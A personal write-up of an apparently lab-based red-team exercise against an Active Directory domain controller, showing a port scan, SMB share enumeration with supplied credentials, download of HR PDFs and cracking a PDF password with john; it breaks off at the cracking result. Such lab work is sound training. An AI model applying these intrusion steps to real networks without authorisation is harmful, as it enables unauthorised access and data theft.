---
created: 2026-12-08
tags:
  - note
  - journal
  - hacksmarter
  - cyberStuff
title: Hacksmarter - welcome
date: 2026-12-08T10:42:51.235Z
lastmod: 2026-12-08T12:35:04.447Z
---
desc:

```
You are a member of the Hack Smarter Red Team. During a phishing engagement, you were able to retrieve credentials for the client's Active Directory environment. Use these credentials to enumerate the environment, elevate your privileges, and demonstrate impact for the client.

e.hills:Il0vemyj0b2025!
```

link:https://www.hacksmarter.org/courses/3d1021e5-39bf-41a6-8120-0d9b3e9c5431/take

enumeration with rustscan

```bash
┌──(k㉿kali)-[~/newhire]
└─ rustscan -a 10.0.19.221 -- -sC -sV
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
RustScan: Making sure 'closed' isn't just a state of mind.

[~] The config file is expected to be at "/home/k/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
Open 10.0.19.221:53
Open 10.0.19.221:88
Open 10.0.19.221:135
Open 10.0.19.221:139
Open 10.0.19.221:389
Open 10.0.19.221:445
Open 10.0.19.221:464
Open 10.0.19.221:593
Open 10.0.19.221:636
Open 10.0.19.221:3269
Open 10.0.19.221:3268
Open 10.0.19.221:9389
Open 10.0.19.221:49664
Open 10.0.19.221:49667
Open 10.0.19.221:49680
Open 10.0.19.221:49682
Open 10.0.19.221:49711
Open 10.0.19.221:49727
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sC -sV" on ip 10.0.19.221
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-08 12:56 +0200
NSE: Loaded 158 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 12:56
Completed NSE at 12:56, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 12:56
Completed NSE at 12:56, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 12:56
Completed NSE at 12:56, 0.00s elapsed
Initiating Ping Scan at 12:56
Scanning 10.0.19.221 [4 ports]
Completed Ping Scan at 12:56, 0.54s elapsed (1 total hosts)
Initiating SYN Stealth Scan at 12:56
Scanning DC01.WELCOME.local (10.0.19.221) [18 ports]
Discovered open port 135/tcp on 10.0.19.221
Discovered open port 139/tcp on 10.0.19.221
Discovered open port 3268/tcp on 10.0.19.221
Discovered open port 389/tcp on 10.0.19.221
Discovered open port 3269/tcp on 10.0.19.221
Discovered open port 49664/tcp on 10.0.19.221
Discovered open port 593/tcp on 10.0.19.221
Discovered open port 49711/tcp on 10.0.19.221
Discovered open port 636/tcp on 10.0.19.221
Discovered open port 9389/tcp on 10.0.19.221
Discovered open port 49682/tcp on 10.0.19.221
Discovered open port 88/tcp on 10.0.19.221
Discovered open port 445/tcp on 10.0.19.221
Increasing send delay for 10.0.19.221 from 0 to 5 due to 11 out of 14 dropped probes since last increase.
Discovered open port 53/tcp on 10.0.19.221
Discovered open port 49667/tcp on 10.0.19.221
Discovered open port 49727/tcp on 10.0.19.221
Discovered open port 49680/tcp on 10.0.19.221
Discovered open port 464/tcp on 10.0.19.221
Completed SYN Stealth Scan at 12:56, 3.34s elapsed (18 total ports)
Initiating Service scan at 12:56
Scanning 18 services on DC01.WELCOME.local (10.0.19.221)
Completed Service scan at 12:57, 57.64s elapsed (18 services on 1 host)
NSE: Script scanning 10.0.19.221.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 12:57
NSE Timing: About 99.96% done; ETC: 12:58 (0:00:00 remaining)
Completed NSE at 12:58, 40.10s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 12:58
Completed NSE at 12:58, 2.61s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 12:58
Completed NSE at 12:58, 0.00s elapsed
Nmap scan report for DC01.WELCOME.local (10.0.19.221)
Host is up, received echo-reply ttl 126 (0.25s latency).
Scanned at 2026-12-08 12:56:39 EET for 104s

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-08 10:56:48Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-08T10:58:20+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Issuer: commonName=WELCOME-CA/domainComponent=WELCOME
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-07T19:06:24
| Not valid after:  2027-12-07T19:06:24
| MD5:     330c be0e 6498 caf1 3947 4881 e6f4 63a1
| SHA-1:   5e43 f608 4e99 a851 4752 b4bb 80a5 b1cc 2892 4313
| SHA-256: acd1 b8cc e9f1 09a8 b7cd 5b61 7c69 3b11 50d9 2950 8a38 fc8b 97d6 1601 3cec bb64
| -----BEGIN CERTIFICATE-----
| MIIF2jCCBMKgAwIBAgITGgAAABUzBHRUlq4NaQAAAAAAFTANBgkqhkiG9w0BAQsF
| ADBFMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxFzAVBgoJkiaJk/IsZAEZFgdXRUxD
| T01FMRMwEQYDVQQDEwpXRUxDT01FLUNBMB4XDTI2MTIwNzE5MDYyNFoXDTI3MTIw
| NzE5MDYyNFowHTEbMBkGA1UEAxMSREMwMS5XRUxDT01FLmxvY2FsMIIBIjANBgkq
| hkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAx+eQWKmA7IBlYvVcePnjab4zCvKZ077M
| UY7Yyt6hR4fs/VNqF3C5IagAXaOCUX/Mt1fpV0mhGrZ5TfbEljpEzbidRkHC1v19
| UrO1anPwJFBxPVhFf8I00oX1/7pqS8jIzQmSL0Tcj5P54TGUcHmSOEtsDqwOf5Oh
| OuVYHRh4NL6eEkSv2QxlhIP3huWgerLztqf/4BSXcx7TACZni+IIXpeIZ3fgJPmU
| 5CZktr0Q/aPsCzKlOGyZxs9eNd5zd5HWf4trkdsYgXcnQ2hEBMfPzYWqs1ReFqN7
| uv3t544jemCK8e/0F036d/BglpbOpM+Vg2rWDS6skDLknmJU76N4WQIDAQABo4IC
| 6TCCAuUwLwYJKwYBBAGCNxQCBCIeIABEAG8AbQBhAGkAbgBDAG8AbgB0AHIAbwBs
| AGwAZQByMB0GA1UdJQQWMBQGCCsGAQUFBwMCBggrBgEFBQcDATAOBgNVHQ8BAf8E
| BAMCBaAweAYJKoZIhvcNAQkPBGswaTAOBggqhkiG9w0DAgICAIAwDgYIKoZIhvcN
| AwQCAgCAMAsGCWCGSAFlAwQBKjALBglghkgBZQMEAS0wCwYJYIZIAWUDBAECMAsG
| CWCGSAFlAwQBBTAHBgUrDgMCBzAKBggqhkiG9w0DBzAdBgNVHQ4EFgQU+NcOC5ss
| AcAjjiQ8tcxCORzxohUwHwYDVR0jBBgwFoAUevxCqEh3+zNtgYgqOs6b/JIrIr8w
| gccGA1UdHwSBvzCBvDCBuaCBtqCBs4aBsGxkYXA6Ly8vQ049V0VMQ09NRS1DQSxD
| Tj1EQzAxLENOPUNEUCxDTj1QdWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxDTj1TZXJ2
| aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPVdFTENPTUUsREM9bG9jYWw/Y2VydGlm
| aWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1
| dGlvblBvaW50MIG+BggrBgEFBQcBAQSBsTCBrjCBqwYIKwYBBQUHMAKGgZ5sZGFw
| Oi8vL0NOPVdFTENPTUUtQ0EsQ049QUlBLENOPVB1YmxpYyUyMEtleSUyMFNlcnZp
| Y2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9V0VMQ09NRSxEQz1s
| b2NhbD9jQUNlcnRpZmljYXRlP2Jhc2U/b2JqZWN0Q2xhc3M9Y2VydGlmaWNhdGlv
| bkF1dGhvcml0eTA+BgNVHREENzA1oB8GCSsGAQQBgjcZAaASBBAybkv9h/o9Trfl
| IQs4hrJUghJEQzAxLldFTENPTUUubG9jYWwwDQYJKoZIhvcNAQELBQADggEBAAi0
| q/7X0WYPiGhtY++st2w5/oN0hvnQRTu24wnUZUY3LqXmeDmqEQ722FNusjn/oATG
| mVbkvnNak33AUJ/4l5wt7wu/ZhM9risvBYhFWKcppBI9sPMTzI/JlmGYlBZxLxNw
| 2CLyC9uphFVfBMiO7Yzs54Nw8RrJe5gonA7cps6xld4onz3iDdgGP50l/ToTa8Tq
| rNlqBYaLNRw2oWhcgbt5AGUYwIknu+XB07RKomo0uqDNeQ7Cq1FH6mZvt7lxo4Jg
| 16vR1AcXmhr2huZps5KCppcRBdfZA3fC06GQKx72C3gJhM+/c/7k1yzIW/2L6VMp
| jk2tVy+9+MRBGjpA4A0=
|_-----END CERTIFICATE-----
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Issuer: commonName=WELCOME-CA/domainComponent=WELCOME
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-07T19:06:24
| Not valid after:  2027-12-07T19:06:24
| MD5:     330c be0e 6498 caf1 3947 4881 e6f4 63a1
| SHA-1:   5e43 f608 4e99 a851 4752 b4bb 80a5 b1cc 2892 4313
| SHA-256: acd1 b8cc e9f1 09a8 b7cd 5b61 7c69 3b11 50d9 2950 8a38 fc8b 97d6 1601 3cec bb64
| -----BEGIN CERTIFICATE-----
| MIIF2jCCBMKgAwIBAgITGgAAABUzBHRUlq4NaQAAAAAAFTANBgkqhkiG9w0BAQsF
| ADBFMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxFzAVBgoJkiaJk/IsZAEZFgdXRUxD
| T01FMRMwEQYDVQQDEwpXRUxDT01FLUNBMB4XDTI2MTIwNzE5MDYyNFoXDTI3MTIw
| NzE5MDYyNFowHTEbMBkGA1UEAxMSREMwMS5XRUxDT01FLmxvY2FsMIIBIjANBgkq
| hkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAx+eQWKmA7IBlYvVcePnjab4zCvKZ077M
| UY7Yyt6hR4fs/VNqF3C5IagAXaOCUX/Mt1fpV0mhGrZ5TfbEljpEzbidRkHC1v19
| UrO1anPwJFBxPVhFf8I00oX1/7pqS8jIzQmSL0Tcj5P54TGUcHmSOEtsDqwOf5Oh
| OuVYHRh4NL6eEkSv2QxlhIP3huWgerLztqf/4BSXcx7TACZni+IIXpeIZ3fgJPmU
| 5CZktr0Q/aPsCzKlOGyZxs9eNd5zd5HWf4trkdsYgXcnQ2hEBMfPzYWqs1ReFqN7
| uv3t544jemCK8e/0F036d/BglpbOpM+Vg2rWDS6skDLknmJU76N4WQIDAQABo4IC
| 6TCCAuUwLwYJKwYBBAGCNxQCBCIeIABEAG8AbQBhAGkAbgBDAG8AbgB0AHIAbwBs
| AGwAZQByMB0GA1UdJQQWMBQGCCsGAQUFBwMCBggrBgEFBQcDATAOBgNVHQ8BAf8E
| BAMCBaAweAYJKoZIhvcNAQkPBGswaTAOBggqhkiG9w0DAgICAIAwDgYIKoZIhvcN
| AwQCAgCAMAsGCWCGSAFlAwQBKjALBglghkgBZQMEAS0wCwYJYIZIAWUDBAECMAsG
| CWCGSAFlAwQBBTAHBgUrDgMCBzAKBggqhkiG9w0DBzAdBgNVHQ4EFgQU+NcOC5ss
| AcAjjiQ8tcxCORzxohUwHwYDVR0jBBgwFoAUevxCqEh3+zNtgYgqOs6b/JIrIr8w
| gccGA1UdHwSBvzCBvDCBuaCBtqCBs4aBsGxkYXA6Ly8vQ049V0VMQ09NRS1DQSxD
| Tj1EQzAxLENOPUNEUCxDTj1QdWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxDTj1TZXJ2
| aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPVdFTENPTUUsREM9bG9jYWw/Y2VydGlm
| aWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1
| dGlvblBvaW50MIG+BggrBgEFBQcBAQSBsTCBrjCBqwYIKwYBBQUHMAKGgZ5sZGFw
| Oi8vL0NOPVdFTENPTUUtQ0EsQ049QUlBLENOPVB1YmxpYyUyMEtleSUyMFNlcnZp
| Y2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9V0VMQ09NRSxEQz1s
| b2NhbD9jQUNlcnRpZmljYXRlP2Jhc2U/b2JqZWN0Q2xhc3M9Y2VydGlmaWNhdGlv
| bkF1dGhvcml0eTA+BgNVHREENzA1oB8GCSsGAQQBgjcZAaASBBAybkv9h/o9Trfl
| IQs4hrJUghJEQzAxLldFTENPTUUubG9jYWwwDQYJKoZIhvcNAQELBQADggEBAAi0
| q/7X0WYPiGhtY++st2w5/oN0hvnQRTu24wnUZUY3LqXmeDmqEQ722FNusjn/oATG
| mVbkvnNak33AUJ/4l5wt7wu/ZhM9risvBYhFWKcppBI9sPMTzI/JlmGYlBZxLxNw
| 2CLyC9uphFVfBMiO7Yzs54Nw8RrJe5gonA7cps6xld4onz3iDdgGP50l/ToTa8Tq
| rNlqBYaLNRw2oWhcgbt5AGUYwIknu+XB07RKomo0uqDNeQ7Cq1FH6mZvt7lxo4Jg
| 16vR1AcXmhr2huZps5KCppcRBdfZA3fC06GQKx72C3gJhM+/c/7k1yzIW/2L6VMp
| jk2tVy+9+MRBGjpA4A0=
|_-----END CERTIFICATE-----
|_ssl-date: 2026-12-08T10:58:20+00:00; -1s from scanner time.
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-08T10:58:20+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Issuer: commonName=WELCOME-CA/domainComponent=WELCOME
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-07T19:06:24
| Not valid after:  2027-12-07T19:06:24
| MD5:     330c be0e 6498 caf1 3947 4881 e6f4 63a1
| SHA-1:   5e43 f608 4e99 a851 4752 b4bb 80a5 b1cc 2892 4313
| SHA-256: acd1 b8cc e9f1 09a8 b7cd 5b61 7c69 3b11 50d9 2950 8a38 fc8b 97d6 1601 3cec bb64
| -----BEGIN CERTIFICATE-----
| MIIF2jCCBMKgAwIBAgITGgAAABUzBHRUlq4NaQAAAAAAFTANBgkqhkiG9w0BAQsF
| ADBFMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxFzAVBgoJkiaJk/IsZAEZFgdXRUxD
| T01FMRMwEQYDVQQDEwpXRUxDT01FLUNBMB4XDTI2MTIwNzE5MDYyNFoXDTI3MTIw
| NzE5MDYyNFowHTEbMBkGA1UEAxMSREMwMS5XRUxDT01FLmxvY2FsMIIBIjANBgkq
| hkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAx+eQWKmA7IBlYvVcePnjab4zCvKZ077M
| UY7Yyt6hR4fs/VNqF3C5IagAXaOCUX/Mt1fpV0mhGrZ5TfbEljpEzbidRkHC1v19
| UrO1anPwJFBxPVhFf8I00oX1/7pqS8jIzQmSL0Tcj5P54TGUcHmSOEtsDqwOf5Oh
| OuVYHRh4NL6eEkSv2QxlhIP3huWgerLztqf/4BSXcx7TACZni+IIXpeIZ3fgJPmU
| 5CZktr0Q/aPsCzKlOGyZxs9eNd5zd5HWf4trkdsYgXcnQ2hEBMfPzYWqs1ReFqN7
| uv3t544jemCK8e/0F036d/BglpbOpM+Vg2rWDS6skDLknmJU76N4WQIDAQABo4IC
| 6TCCAuUwLwYJKwYBBAGCNxQCBCIeIABEAG8AbQBhAGkAbgBDAG8AbgB0AHIAbwBs
| AGwAZQByMB0GA1UdJQQWMBQGCCsGAQUFBwMCBggrBgEFBQcDATAOBgNVHQ8BAf8E
| BAMCBaAweAYJKoZIhvcNAQkPBGswaTAOBggqhkiG9w0DAgICAIAwDgYIKoZIhvcN
| AwQCAgCAMAsGCWCGSAFlAwQBKjALBglghkgBZQMEAS0wCwYJYIZIAWUDBAECMAsG
| CWCGSAFlAwQBBTAHBgUrDgMCBzAKBggqhkiG9w0DBzAdBgNVHQ4EFgQU+NcOC5ss
| AcAjjiQ8tcxCORzxohUwHwYDVR0jBBgwFoAUevxCqEh3+zNtgYgqOs6b/JIrIr8w
| gccGA1UdHwSBvzCBvDCBuaCBtqCBs4aBsGxkYXA6Ly8vQ049V0VMQ09NRS1DQSxD
| Tj1EQzAxLENOPUNEUCxDTj1QdWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxDTj1TZXJ2
| aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPVdFTENPTUUsREM9bG9jYWw/Y2VydGlm
| aWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1
| dGlvblBvaW50MIG+BggrBgEFBQcBAQSBsTCBrjCBqwYIKwYBBQUHMAKGgZ5sZGFw
| Oi8vL0NOPVdFTENPTUUtQ0EsQ049QUlBLENOPVB1YmxpYyUyMEtleSUyMFNlcnZp
| Y2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9V0VMQ09NRSxEQz1s
| b2NhbD9jQUNlcnRpZmljYXRlP2Jhc2U/b2JqZWN0Q2xhc3M9Y2VydGlmaWNhdGlv
| bkF1dGhvcml0eTA+BgNVHREENzA1oB8GCSsGAQQBgjcZAaASBBAybkv9h/o9Trfl
| IQs4hrJUghJEQzAxLldFTENPTUUubG9jYWwwDQYJKoZIhvcNAQELBQADggEBAAi0
| q/7X0WYPiGhtY++st2w5/oN0hvnQRTu24wnUZUY3LqXmeDmqEQ722FNusjn/oATG
| mVbkvnNak33AUJ/4l5wt7wu/ZhM9risvBYhFWKcppBI9sPMTzI/JlmGYlBZxLxNw
| 2CLyC9uphFVfBMiO7Yzs54Nw8RrJe5gonA7cps6xld4onz3iDdgGP50l/ToTa8Tq
| rNlqBYaLNRw2oWhcgbt5AGUYwIknu+XB07RKomo0uqDNeQ7Cq1FH6mZvt7lxo4Jg
| 16vR1AcXmhr2huZps5KCppcRBdfZA3fC06GQKx72C3gJhM+/c/7k1yzIW/2L6VMp
| jk2tVy+9+MRBGjpA4A0=
|_-----END CERTIFICATE-----
3269/tcp  open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-08T10:58:20+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Issuer: commonName=WELCOME-CA/domainComponent=WELCOME
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-07T19:06:24
| Not valid after:  2027-12-07T19:06:24
| MD5:     330c be0e 6498 caf1 3947 4881 e6f4 63a1
| SHA-1:   5e43 f608 4e99 a851 4752 b4bb 80a5 b1cc 2892 4313
| SHA-256: acd1 b8cc e9f1 09a8 b7cd 5b61 7c69 3b11 50d9 2950 8a38 fc8b 97d6 1601 3cec bb64
| -----BEGIN CERTIFICATE-----
| MIIF2jCCBMKgAwIBAgITGgAAABUzBHRUlq4NaQAAAAAAFTANBgkqhkiG9w0BAQsF
| ADBFMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxFzAVBgoJkiaJk/IsZAEZFgdXRUxD
| T01FMRMwEQYDVQQDEwpXRUxDT01FLUNBMB4XDTI2MTIwNzE5MDYyNFoXDTI3MTIw
| NzE5MDYyNFowHTEbMBkGA1UEAxMSREMwMS5XRUxDT01FLmxvY2FsMIIBIjANBgkq
| hkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAx+eQWKmA7IBlYvVcePnjab4zCvKZ077M
| UY7Yyt6hR4fs/VNqF3C5IagAXaOCUX/Mt1fpV0mhGrZ5TfbEljpEzbidRkHC1v19
| UrO1anPwJFBxPVhFf8I00oX1/7pqS8jIzQmSL0Tcj5P54TGUcHmSOEtsDqwOf5Oh
| OuVYHRh4NL6eEkSv2QxlhIP3huWgerLztqf/4BSXcx7TACZni+IIXpeIZ3fgJPmU
| 5CZktr0Q/aPsCzKlOGyZxs9eNd5zd5HWf4trkdsYgXcnQ2hEBMfPzYWqs1ReFqN7
| uv3t544jemCK8e/0F036d/BglpbOpM+Vg2rWDS6skDLknmJU76N4WQIDAQABo4IC
| 6TCCAuUwLwYJKwYBBAGCNxQCBCIeIABEAG8AbQBhAGkAbgBDAG8AbgB0AHIAbwBs
| AGwAZQByMB0GA1UdJQQWMBQGCCsGAQUFBwMCBggrBgEFBQcDATAOBgNVHQ8BAf8E
| BAMCBaAweAYJKoZIhvcNAQkPBGswaTAOBggqhkiG9w0DAgICAIAwDgYIKoZIhvcN
| AwQCAgCAMAsGCWCGSAFlAwQBKjALBglghkgBZQMEAS0wCwYJYIZIAWUDBAECMAsG
| CWCGSAFlAwQBBTAHBgUrDgMCBzAKBggqhkiG9w0DBzAdBgNVHQ4EFgQU+NcOC5ss
| AcAjjiQ8tcxCORzxohUwHwYDVR0jBBgwFoAUevxCqEh3+zNtgYgqOs6b/JIrIr8w
| gccGA1UdHwSBvzCBvDCBuaCBtqCBs4aBsGxkYXA6Ly8vQ049V0VMQ09NRS1DQSxD
| Tj1EQzAxLENOPUNEUCxDTj1QdWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxDTj1TZXJ2
| aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPVdFTENPTUUsREM9bG9jYWw/Y2VydGlm
| aWNhdGVSZXZvY2F0aW9uTGlzdD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1
| dGlvblBvaW50MIG+BggrBgEFBQcBAQSBsTCBrjCBqwYIKwYBBQUHMAKGgZ5sZGFw
| Oi8vL0NOPVdFTENPTUUtQ0EsQ049QUlBLENOPVB1YmxpYyUyMEtleSUyMFNlcnZp
| Y2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9V0VMQ09NRSxEQz1s
| b2NhbD9jQUNlcnRpZmljYXRlP2Jhc2U/b2JqZWN0Q2xhc3M9Y2VydGlmaWNhdGlv
| bkF1dGhvcml0eTA+BgNVHREENzA1oB8GCSsGAQQBgjcZAaASBBAybkv9h/o9Trfl
| IQs4hrJUghJEQzAxLldFTENPTUUubG9jYWwwDQYJKoZIhvcNAQELBQADggEBAAi0
| q/7X0WYPiGhtY++st2w5/oN0hvnQRTu24wnUZUY3LqXmeDmqEQ722FNusjn/oATG
| mVbkvnNak33AUJ/4l5wt7wu/ZhM9risvBYhFWKcppBI9sPMTzI/JlmGYlBZxLxNw
| 2CLyC9uphFVfBMiO7Yzs54Nw8RrJe5gonA7cps6xld4onz3iDdgGP50l/ToTa8Tq
| rNlqBYaLNRw2oWhcgbt5AGUYwIknu+XB07RKomo0uqDNeQ7Cq1FH6mZvt7lxo4Jg
| 16vR1AcXmhr2huZps5KCppcRBdfZA3fC06GQKx72C3gJhM+/c/7k1yzIW/2L6VMp
| jk2tVy+9+MRBGjpA4A0=
|_-----END CERTIFICATE-----
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49667/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49680/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
49682/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49711/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49727/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 51869/tcp): CLEAN (Timeout)
|   Check 2 (port 10237/tcp): CLEAN (Timeout)
|   Check 3 (port 44952/udp): CLEAN (Timeout)
|   Check 4 (port 44437/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
|_clock-skew: mean: -1s, deviation: 0s, median: -1s
| smb2-time:
|   date: 2026-12-08T10:57:42
|_  start_date: N/A

NSE: Script Post-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 12:58
Completed NSE at 12:58, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 12:58
Completed NSE at 12:58, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 12:58
Completed NSE at 12:58, 0.00s elapsed
Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 104.45 seconds
           Raw packets sent: 35 (1.516KB) | Rcvd: 23 (1.236KB)
```

lets create a new host file

```bash
┌──(k㉿kali)-[~]
└─ echo "10.0.19.221 DC01.WELCOME.local WELCOME.local" | sudo tee -a /etc/hosts
[sudo] password for k:
10.0.19.221 DC01.WELCOME.local WELCOME.local
```

verify the shares that the provided user has access tot

```bash
┌──(k㉿kali)-[~]
└─ nxc smb WELCOME.local -u 'e.hills' -p 'Il0vemyj0b2025!' --shares
SMB         10.0.19.221     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.0.19.221     445    DC01             [+] WELCOME.local\e.hills:Il0vemyj0b2025!
SMB         10.0.19.221     445    DC01             [*] Enumerated shares
SMB         10.0.19.221     445    DC01             Share           Permissions     Remark
SMB         10.0.19.221     445    DC01             -----           -----------     ------
SMB         10.0.19.221     445    DC01             ADMIN$                          Remote Admin
SMB         10.0.19.221     445    DC01             C$                              Default share
SMB         10.0.19.221     445    DC01             Human Resources READ
SMB         10.0.19.221     445    DC01             IPC$            READ            Remote IPC
SMB         10.0.19.221     445    DC01             NETLOGON        READ            Logon server share
SMB         10.0.19.221     445    DC01             SYSVOL          READ            Logon server share

┌──(k㉿kali)-[~]
└─
```

we have access to the human resources share, lets check it out

```bash
┌──(k㉿kali)-[~/welcome]
└─ smbclient //WELCOME.local/'Human Resources' -U 'e.hills%Il0vemyj0b2025!'
Try "help" to get a list of possible commands.
smb: \> mget *
Get file Welcome 2025 Holiday Schedule.pdf? y
getting file \Welcome 2025 Holiday Schedule.pdf of size 84715 as Welcome 2025 Holiday Schedule.pdf (31.2 KiloBytes/sec) (average 31.2 KiloBytes/sec)
Get file Welcome Benefits.pdf? y
getting file \Welcome Benefits.pdf of size 81466 as Welcome Benefits.pdf (56.7 KiloBytes/sec) (average 40.1 KiloBytes/sec)
Get file Welcome Handbook Excerpts.pdf? y
getting file \Welcome Handbook Excerpts.pdf of size 82644 as Welcome Handbook Excerpts.pdf (91.0 KiloBytes/sec) (average 49.2 KiloBytes/sec)
Get file Welcome Performance Review Guide.pdf? y
getting file \Welcome Performance Review Guide.pdf of size 79823 as Welcome Performance Review Guide.pdf (69.7 KiloBytes/sec) (average 53.0 KiloBytes/sec)
Get file Welcome Start Guide.pdf? y
getting file \Welcome Start Guide.pdf of size 89511 as Welcome Start Guide.pdf (84.4 KiloBytes/sec) (average 57.6 KiloBytes/sec)
ysmb: \> exit

┌──(k㉿kali)-[~/welcome]
└─ ls
'Welcome 2025 Holiday Schedule.pdf'  'Welcome Benefits.pdf'  'Welcome Handbook Excerpts.pdf'  'Welcome Performance Review Guide.pdf'  'Welcome Start Guide.pdf'

```

the pdfs are password protected , we gonna use john to crack the password

```
┌──(k㉿kali)-[~/welcome]
└─ pdf2john "Welcome Start Guide.pdf" > pdf_hash.txt
john pdf_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (PDF [MD5 SHA2 RC4/AES 32/64])
Cost 1 (revision) is 4 for all loaded hashes
Will run 12 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
{redacted}   (Welcome Start Guide.pdf)
